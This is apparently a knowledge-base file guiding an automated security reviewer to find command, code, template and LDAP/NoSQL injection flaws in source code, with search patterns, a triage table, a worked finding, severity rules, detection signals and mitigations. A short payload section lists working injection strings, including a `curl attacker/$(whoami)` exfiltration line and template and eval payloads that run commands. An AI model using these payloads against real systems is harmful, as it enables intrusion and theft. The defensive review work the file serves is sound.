---
name: sh-kb-injection
description: "Knowledge base for finding command/OS injection, template injection (SSTI), code injection (eval), and LDAP/NoSQL/expression injection. Use when hunting injection into shells, template engines, interpreters, or directory queries. CWE-77/78/94/917, OWASP A03:2021-Injection."
---

# Command / Code / Template Injection - Hunter Knowledge Base

Attacker input is interpreted as an OS command, program code, template expression, or query language.
Frequently yields remote code execution - treat confirmed cases as critical.

## Procedure (do these in order)

All commands run from the target root. `G` means
`grep -rnE --exclude-dir={.git,node_modules,vendor,dist,build}`.

1. **Find command execution.**
   `G 'shell *= *True|os\.system|os\.popen|subprocess\.|commands\.get|child_process|\bexec(Sync|File)?\(|spawn(Sync)?\(|Runtime\.getRuntime|ProcessBuilder|shell_exec|passthru|proc_open|popen\(|system\(|Process\.Start|exec\.Command|Kernel\.system|%x\(|IO\.popen' .`
   Also grep for a line that starts with a backtick command in Ruby, PHP or Perl files.
2. **Find code and expression evaluation.**
   `G '\beval\(|\bexec\(|compile\(|new Function\(|vm\.run|setTimeout\(["'\'']|GroovyShell|ScriptEngine|parseExpression|SpelExpressionParser|OgnlUtil|call_user_func|create_function|assert\(\$|instance_eval|class_eval|constantize|\.send\(' .`
3. **Find template rendering from strings.**
   `G 'render_template_string|from_string\(|Template\(|jinja2\.Environment|Environment\(|Mustache\.render|Handlebars\.compile|ejs\.render\(|pug\.render|nunjucks\.renderString|ERB\.new|Liquid::Template\.parse|Velocity\.evaluate|freemarker.*Template\(|Twig.*createTemplate' .`
4. **One work-list row per hit.** For each, write the call form from the line itself:
   - command: `shell string` (one string run by a shell) or `argument list` (a list or array, no shell);
   - eval: `evaluates a string`;
   - template: `template text is a variable` or `template is a constant file or name, data passed as context`.
5. **Trace every variable part backwards.** From each variable in the string, list or template text, follow
   assignments and callers to a request value (param, body, header, cookie, file name), a stored value, an
   environment variable, or a constant. Write each hop as `file:line: what happens to the value`.
6. **Check what stands between.** Allowlist (`if x not in {...}`), strict anchored regex, integer conversion
   (`int(x)`), quoting (`shlex.quote`), or nothing. Write the line. A denylist of characters counts as nothing.
7. **Argument injection.** For `argument list` rows where a request value is an element: can the value start
   with `-`? Is there a `--` before it? Does the program have options that write files or run commands
   (`git`, `tar`, `curl`, `ssh`, `find`, `zip`, `ffmpeg`, `convert`)?
8. **Second-order.** For values that are stored and used later (file names, host names, repository URLs,
   profile fields, webhook targets), find the worker, cron job or admin tool that puts them into a command
   or template, and trace from the storing handler.
9. **Wrappers.** `G 'def (run|sh|shell|execute|cmd|git|ffmpeg|convert|ping)[a-z_]*\(|function (run|sh|exec|shell)[A-Za-z]*\(' .`
   For each project wrapper that reaches a sink, list its callers and trace each caller's arguments (step 5).
10. **Variants and ledger.** For each candidate, grep the same wrapper and the same string-building pattern in
    all files. Write one `attempts.md` block per work-list row or wrapper, including clean ones.

## Finding or not (decision table)

Take the first row that matches.

| # | What the code shows | Outcome |
|---|---|---|
| 1 | `shell string`, a request or stored value in the string, nothing or only a denylist between | candidate, 80+ |
| 2 | `evaluates a string` containing a request or stored value | candidate, 80+ |
| 3 | `template text is a variable` built from a request or stored value | candidate, 80+ |
| 4 | `shell string` with the value passed through `shlex.quote` or `escapeshellarg` in every place it appears | candidate, under 50 (say why quoting may not hold: inside quotes, as an option) or clean; say which |
| 5 | `argument list`, request value is an element, it can start with `-`, no `--` before it, and the program has a dangerous option | candidate, 50 to 79 |
| 6 | `argument list`, the value is converted with `int()` or picked from an allowlist, or follows `--` | clean (name the line) |
| 7 | `shell string` or `argument list` made only of constants and server-side config | clean |
| 8 | Template is a constant file or name and the request value is only in the context data | clean for this class (if autoescape is off, write a ledger note for `xss`; do not file a second finding) |
| 9 | The value is checked against a fixed allowlist or a fully anchored regex of safe characters before use | clean (name the line) |
| 10 | The trace ends at a stored value whose writer you could not find | inconclusive: name the store and field |
| 11 | Otherwise | inconclusive: say where the trace stops |

## Worked example

`app/export.py` and `app/thumbs.py`:

```python
# app/export.py
 8  @bp.route("/reports/<int:report_id>/export")
 9  def export_report(report_id):
10      fmt = request.args.get("fmt", "pdf")
11      cmd = f"report-tool --format {fmt} --id {report_id}"
12      subprocess.run(cmd, shell=True, check=True)
13      return send_file(f"/var/reports/{report_id}.out")

# app/thumbs.py
20  def make_thumb(image_id: str):
21      size = int(request.args.get("size", "128"))
22      subprocess.run(["convert", f"/data/img/{int(image_id)}.png", "-resize", str(size), "/tmp/t.png"])
```

Both lines match the grep for `subprocess.`. The procedure separates them:

- `export.py:12`: step 4 `shell string`. Step 5: `cmd` (line 11) contains `fmt`, which is
  `request.args.get("fmt")` (line 10); `report_id` is an `int` from the route converter. Step 6: nothing.
  Row 1: candidate, 80+.
- `thumbs.py:22`: `argument list`, no shell. Variable elements are `int(image_id)` and `str(size)` where `size`
  went through `int()` at line 21. Row 6: clean.

```json
{"id": "SH-INJECTION-001", "class": "injection", "title": "Report export passes the requested format into a shell command", "severity": "critical", "cwe": ["CWE-78"], "owasp": ["A03:2021-Injection"], "file": "app/export.py", "line": 12, "source": "app/export.py:10 query parameter fmt of GET /reports/<id>/export", "sink": "app/export.py:12 subprocess.run(cmd, shell=True)", "data_flow": [{"file": "app/export.py", "line": 10, "note": "fmt = request.args.get('fmt', 'pdf'): attacker-controlled string, no validation"}, {"file": "app/export.py", "line": 11, "note": "fmt formatted into the command string cmd"}, {"file": "app/export.py", "line": 12, "note": "cmd executed by a shell (shell=True): metacharacters in fmt are interpreted"}], "why_it_matters": "A logged-in user can run any operating system command as the application user.", "payload": "GET /reports/7/export?fmt=pdf;id", "mitigation": "Pick fmt from an allowlist ({'pdf','csv'}) and call subprocess.run(['report-tool', '--format', fmt, '--id', str(report_id)]) with no shell.", "evidence": "app/export.py:11\n    cmd = f\"report-tool --format {fmt} --id {report_id}\"\napp/export.py:12\n    subprocess.run(cmd, shell=True, check=True)\nNot checked: whether report-tool itself is installed on production hosts.", "confidence": 90, "status": "candidate"}
```

```
## [injection] app/thumbs.py make_thumb - run-20260101-000000 #2
- technique: grep command execution, call form per hit, backward trace of each variable element
- scope: app/thumbs.py:22 subprocess.run
- result: clean
- notes: argument list without a shell; variable elements pass int() at app/thumbs.py:21 and :22
```

## Severity for this class

| What the injection reaches | Severity |
|---|---|
| Operating system commands or code evaluation from a request | critical |
| Server-side template evaluation with attacker template text | critical (high when the engine is sandboxed and no escape is known) |
| Argument injection into a program with a file-write or execute option | high |
| Second-order command or template injection that needs an admin or a job to trigger | high |
| LDAP, XPath or expression injection limited to reading or bypassing a filter | high or medium, by the data |

Reachability (from `<plugin_root>/references/severity-rubric.md` section 1, which wins over this table): the
severities above are for a route that needs NO login, unless the row says who can reach it. When any
signed-in user is needed, `critical` becomes `high` and the other values stay. When only an admin or an
internal caller can reach it, use one band lower than the signed-in value. Open registration still
counts as signed-in. This is the hunter's first severity; the verifier sets the final one from CVSS.

## Sub-classes & sinks
### OS command injection (CWE-78)
- **Python**: `os.system`, `subprocess.*(..., shell=True)`, `os.popen`, `commands.getoutput`.
- **JS/TS**: `child_process.exec`, `execSync`, `spawn(cmd, {shell:true})`, backtick shell libs.
- **Java**: `Runtime.exec(String)`, `ProcessBuilder` with a shell string. **PHP**: `system`, `exec`,
  `shell_exec`, `passthru`, backticks, `popen`, `proc_open`. **Go**: `exec.Command("sh","-c",str)`.
- **Ruby**: backticks, `system`, `%x[]`, `Open3` with a shell string.
- **C#**: `Process.Start` with `UseShellExecute=true` or `cmd /c` + string; `ProcessStartInfo.Arguments` built by
  concatenation (argument injection). **Node**: `exec`/`execSync` with template literals; `shelljs.exec`.
- **Argument injection (no shell needed)**: user value becomes an option of a fixed binary (`git`, `tar`, `curl`,
  `ssh`, `rsync`, `find`, `convert`, `zip`, `wget`): a leading `-` or `--option=value` is parsed as a flag. Seen
  with list-form `subprocess.run(["git", "clone", url])`. Safe only with a `--` terminator, an allowlist, or
  a check that rejects a leading `-`. Also check Windows `cmd.exe`/batch quoting, which differs from POSIX.
Danger: user data concatenated into the command string; shell metacharacters `; | & $() \`\` > <` not neutralized.

### Code / eval injection (CWE-94/95)
`eval`, `exec`, `Function(`, `setTimeout(str)`, `vm.runInContext`, `pickle`/`yaml.load` (see deserialization),
PHP `eval`/`assert`/`create_function`, Ruby `eval`/`instance_eval`/`send(userStr)`.

Also: `eval`-like config (Spring `@Value`/SpEL evaluated on user strings, Groovy `GroovyShell.evaluate`, Rhino/
Nashorn script engines, `ScriptEngine.eval`), JS `new Function`, `require(userPath)`/dynamic `import(user)`, Python
`__import__`/`getattr(mod, user)()`, `compile(`, Django/Rails/Laravel **dynamic dispatch** (`send`, `public_send`,
`constantize`, `call_user_func($user)`, `$$var`), and `preg_replace` with the removed `/e` modifier on old PHP.

### Server-Side Template Injection (SSTI, CWE-1336)
User input concatenated into a template *before* compilation: Jinja2 `Template(userStr).render()`,
`render_template_string(user)`, Twig, Freemarker, Velocity, Handlebars, ERB `ERB.new(user)`, Thymeleaf
expressions, Go `text/template` parsing user strings. (Passing user data as a *context variable* is safe;
compiling user data as the *template* is not.) Also: Pug/EJS/Nunjucks/Mustache-with-partials `render(userString)`,
Smarty `fetch("string:" . $user)`, Blade `Blade::render($user)`, Razor/RazorEngine runtime compile, Django
`Template(user)`/`Engine.from_string(user)`, Spring view names built from input (`return "x/" + param` resolves
expressions in some Thymeleaf setups), and **stored** templates (email/notification/report/CMS templates editable by
a tenant admin) that render server-side. A reflected value that is evaluated (`{{7*7}}` gives 49) is the tell.

### LDAP / expression / NoSQL injection
LDAP filters built by concat (CWE-90): `(&(uid=<user>)...)`. NoSQL `$where`, operator injection (see
`<skills_root>/sh-kb-sqli/references/cheatsheet.md`): Express `findOne({user: req.body.user, pass: req.body.pass})` where JSON or `qs` bracket syntax
(`pass[$ne]=x`) supplies an object; Mongoose `$where`/`$function`; Python `pymongo` fed `request.json`. SpEL/OGNL/
MVEL expression eval on user input (CWE-917).
Related, owned by sibling KBs but often found here: XPath injection, header/CRLF injection (CWE-113), SMTP header
injection in mail `To`/`Subject`, log injection, CSV/formula injection, and argument injection into SQL-like
engines. Note them in `attempts.md` for the owning hunter rather than filing.

## Variant hunting
Once one injection is found: grep the same wrapper or helper for every caller; search for the same string-building
pattern (`f"...{x}"`, `"..." + x`, template literal) next to other `exec`-family calls; check sibling endpoints that
accept the same field (an upload name, `host`, `url`, `branch`, `format`, `lang` parameter); check the admin,
cron, import/export, health-check, diagnostic, and "test connection" features, which commonly shell out; check
copy-pasted code in other services, scripts, and CI workflows; look for the same parameter reaching both a safe and an
unsafe call (the unsafe twin was missed in the fix).

## Payloads / PoC
- Command: `; id`, `| id`, `$(id)`, `` `id` ``, `& ping -c1 attacker`, newline `%0a id`. OOB: `; curl attacker/$(whoami)`.
- SSTI (Jinja2): `{{7*7}}` -> `49` confirms; escalate `{{ ''.__class__.__mro__[1].__subclasses__() }}` ... RCE gadget.
- SSTI (Freemarker): `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}`.
- eval (JS): `1;process.mainModule.require('child_process').execSync('id')`.
- LDAP: `*)(uid=*))(|(uid=*` for auth bypass / enumeration.

## False-positive filters
- **Argument vector, no shell**: list-form `subprocess.run([...])`, `execFile`, `spawn` without `shell:true`,
  `ProcessBuilder` with separate args - arguments can't inject commands.
- Input strictly validated/allowlisted (enum of allowed commands), or a numeric/enum type.
- Template compiled from a **constant**; user data only supplied as bound context variables.
- Fully hardcoded command with no user data.
- The value is validated to a numeric/enum/UUID/strict regex (`^[A-Za-z0-9_.-]+$` with no leading `-`) before it
  reaches the sink; check the regex is anchored (`\A...\z`, `fullmatch`, not Python `re.match` with `$` allowing a
  trailing newline) and applied to the same value that is used.
- Escaping helpers used correctly: `shlex.quote`/`escapeshellarg` around the *whole* argument and not inside an
  already-quoted string; they do not help argument injection, and `escapeshellcmd` is not a safe substitute.
- Template engine in a sandboxed mode **and** user data limited to the sandbox's reach; note sandboxes have been
  escaped, so report as lower confidence rather than dismissing.
- Real evidence of a finding: a traced path from an attacker-reachable source to the sink with the quoting/escaping
  state at the sink shown (shell string, vector, template source), and a minimal test string that would change
  meaning there. For blind cases, say so and give the out-of-band check.

## Detection signals (for defenders)
- **Logs needed**: web/proxy/WAF logs (full URL, body where permitted, headers), application logs and exception
  traces, EDR or auditd process-creation events with parent process and command line, container runtime and
  Kubernetes audit events, egress firewall/DNS/proxy logs.
- **Attempts**: shell metacharacters, newlines, backticks, `$(`, or leading `-` in parameters that normally hold
  identifiers/hostnames/filenames; template delimiters (`{{`, `${`, `<%`, `#{`) in fields that are not template
  fields; operator-shaped JSON values (`{"$ne":...}`) where a string is expected; bursts of 500s or timing
  anomalies on one parameter (blind probing with sleeps).
- **Success**: the application runtime process (web server, python, node, java, php-fpm, ruby, dotnet) spawning a
  shell or recon/network binary (`sh`, `bash`, `cmd.exe`, `powershell.exe`, `id`, `whoami`, `curl`, `wget`, `nc`,
  `ping`/`nslookup` to unusual hosts); child processes of an app that normally never spawns any; DNS lookups to
  unfamiliar domains from the app host right after a request (out-of-band confirmation); new files or cron entries
  written by the app user; reads of `/etc/passwd`, cloud metadata endpoint, or environment secrets by the app.
- **Behaviour detection ideas**: (1) process-creation rule on parent in {web server, app runtime} and child in
  {shell, interpreter, download or recon tools}, optionally excluding a baselined allowlist of legitimate children;
  (2) join inbound request time to first-seen outbound DNS/HTTP destinations from the same host within a few seconds.
- **ATT&CK**: T1190 (Exploit Public-Facing Application), T1059 (Command and Scripting Interpreter; .004 Unix
  Shell, .003 Windows Command Shell), T1505.003 (Web Shell) if persistence is dropped.

## CWE / OWASP / severity
CWE-77/78 (command), CWE-94 (code), CWE-1336 (SSTI), CWE-90 (LDAP), CWE-917 (expression). OWASP A03:2021.
Confirmed RCE -> **critical**; blind/limited -> high.

## Chaining hints
Any of these -> RCE -> read `secrets`/env -> lateral movement; SSTI often escalates from a reflected value;
LDAP injection -> `auth` bypass. RCE is usually a chain terminus (full compromise).

## Mitigation
Avoid shells: use argument-vector APIs (no `shell=True`). Never `eval` user input. Never compile templates
from user input; pass data as context only. Parameterize/escape LDAP filters. Allowlist where a set of
commands is genuinely needed. Run with least privilege and in a sandbox/container.
